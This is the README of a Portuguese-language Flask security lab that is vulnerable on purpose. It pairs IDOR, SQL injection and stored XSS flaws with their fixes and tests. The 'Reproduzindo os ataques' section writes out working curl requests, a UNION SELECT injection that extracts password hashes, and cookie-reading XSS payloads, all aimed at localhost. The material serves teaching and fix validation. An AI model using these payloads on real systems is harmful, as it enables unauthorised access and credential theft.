# appsec-lab — laboratório de falhas web (OWASP Top 10)

Mini-aplicação **Flask** feita para estudar, explorar e **corrigir** vulnerabilidades web
comuns. Para cada falha há duas versões no histórico: a vulnerável e a corrigida, com
testes automatizados que provam a diferença.

> ⚠️ **Aviso:** esta aplicação é vulnerável **de propósito**. Rode apenas localmente
> (`127.0.0.1`). Nunca a exponha na internet.

## Por que este projeto

Em segurança de aplicações, achar a falha é só metade do trabalho. A outra metade é
**explicar o risco para o time de desenvolvimento e validar a correção**. Este repositório
mostra as duas pontas: o ataque e o conserto, lado a lado.

## Como as branches funcionam

| Branch | O que tem |
|---|---|
| `vulneravel` | a aplicação com as falhas, para exploração |
| `corrigido`  | as mesmas rotas, já corrigidas, com testes passando |

Para ver o "antes e depois" de uma falha:

```bash
git diff vulneravel corrigido -- app.py
```

## Como rodar

```bash
python3 -m venv .venv
.venv/bin/pip install -r requirements.txt
.venv/bin/python app.py
```

A aplicação sobe em `http://127.0.0.1:5000`. Usuários de teste (fictícios):

| Usuário | Senha | Papel |
|---|---|---|
| `alice` | `alice123` | usuário comum |
| `bob`   | `bob123`   | usuário comum |

> O banco (`lab.db`) é recriado a cada inicialização, então o lab sempre volta ao
> estado inicial.

## Rodando os testes

```bash
.venv/bin/python -m unittest -v
```

Na branch `corrigido` todos passam. Na `vulneravel`, os testes de ataque **falham** —
é a prova de que a falha existe.

## Falhas abordadas

### 1. IDOR — Broken Access Control (OWASP A01)
A rota `GET/PUT /notes/<id>` verificava se o usuário estava **logado**, mas não se a nota
**pertencia a ele**. Trocando o id na URL, um usuário lia e alterava as notas de outro.
**Correção:** filtrar a consulta por `owner_id = <usuário da sessão>` e responder `404`
para notas de terceiros (evita enumeração de ids).

### 2. SQL Injection (OWASP A03)
A busca `GET /notes/search` montava o SQL concatenando o termo digitado. Com
`%' UNION SELECT ... FROM users --` era possível extrair usuários e hashes de senha.
**Correção:** consulta parametrizada (`?`) e mensagem de erro genérica (o detalhe vai
só para o log do servidor).

### 3. Stored XSS (OWASP A03)
O mural (`/mural`) inseria as mensagens no HTML sem tratamento. Uma mensagem com
`<script>` era executada no navegador de **todos** que abrissem a página, permitindo
agir em nome da vítima (ex.: ler as notas dela).
**Correção:** *output encoding* com `markupsafe.escape()` (o dado é guardado cru e
escapado só na saída HTML) e cabeçalho `Content-Security-Policy` como defesa em
profundidade.

## Reproduzindo os ataques

Os comandos abaixo foram os usados para explorar cada falha. Rode-os com a aplicação
no ar, primeiro na branch `vulneravel` e depois na `corrigido`, e compare as respostas.

### Preparação: login como Alice

```bash
curl -i -c /tmp/alice.txt -H 'Content-Type: application/json' \
  -d '{"username":"alice","password":"alice123"}' http://127.0.0.1:5000/login
```

O `-c` guarda o cookie de sessão em `/tmp/alice.txt`; os próximos comandos usam `-b`
para enviá-lo.

### 1. IDOR

```bash
# notas da própria Alice (ids 1 e 2)
curl -i -b /tmp/alice.txt http://127.0.0.1:5000/notes

# ler a nota 3, que pertence ao Bob
curl -i -b /tmp/alice.txt http://127.0.0.1:5000/notes/3

# alterar a nota 3 do Bob
curl -i -b /tmp/alice.txt -X PUT -H 'Content-Type: application/json' \
  -d '{"title":"hackeado","content":"alice esteve aqui"}' http://127.0.0.1:5000/notes/3
```

| | `vulneravel` | `corrigido` |
|---|---|---|
| `GET /notes/3` | `200` com "Segredo do Bob" | `404` "nota não encontrada" |
| `PUT /notes/3` | `200` "nota atualizada" | `404` "nota não encontrada" |

### 2. SQL Injection

```bash
# linha de base: busca normal
curl -s -G -b /tmp/alice.txt --data-urlencode "q=Lista" http://127.0.0.1:5000/notes/search

# detecção: uma aspa simples quebra o SQL
curl -s -G -b /tmp/alice.txt --data-urlencode "q='" http://127.0.0.1:5000/notes/search

# bypass do filtro de dono
curl -s -G -b /tmp/alice.txt --data-urlencode "q=%' OR 1=1 --" http://127.0.0.1:5000/notes/search

# extração de outra tabela
curl -s -G -b /tmp/alice.txt \
  --data-urlencode "q=%' UNION SELECT id, username || ':' || password FROM users --" \
  http://127.0.0.1:5000/notes/search
```

| Payload | `vulneravel` | `corrigido` |
|---|---|---|
| `'` | `500` com erro do SQLite e a query exposta | `200` `[]` |
| `%' OR 1=1 --` | notas de todos, incluindo a do Bob | `200` `[]` |
| `%' UNION SELECT ...` | usuários e hashes scrypt | `200` `[]` |

### 3. Stored XSS

Feito no navegador, com dois usuários em janelas separadas (uma normal e uma privada):

1. Entre em `http://127.0.0.1:5000/` como **alice** e publique no mural:
   ```html
   <img src=x onerror="document.body.insertAdjacentHTML('beforeend','<p style=color:red>XSS EXECUTOU</p>')">
   ```
2. Publique também um payload que tenta ler o cookie:
   ```html
   <img src=x onerror="document.body.insertAdjacentHTML('beforeend','<p>Cookie: ['+document.cookie+']</p>')">
   ```
3. Na outra janela, entre como **bob** e abra o mural.

| | `vulneravel` | `corrigido` |
|---|---|---|
| Mensagem com HTML | executada no navegador do Bob | exibida como texto |
| `document.cookie` | vazio: o cookie é `HttpOnly` | (script não executa) |

Mesmo sem acesso ao cookie, um script injetado consegue fazer requisições **em nome da
vítima**, porque o navegador envia o cookie automaticamente. No lab, um payload com
`fetch('/notes')` leu as notas do Bob e as publicou no mural em nome dele. O `HttpOnly`
reduz o impacto, mas não substitui a correção do XSS.

## Stack

Python 3 · Flask · SQLite · unittest

---

*Projeto educacional de segurança ofensiva/defensiva. Todas as contas e dados são
fictícios.*
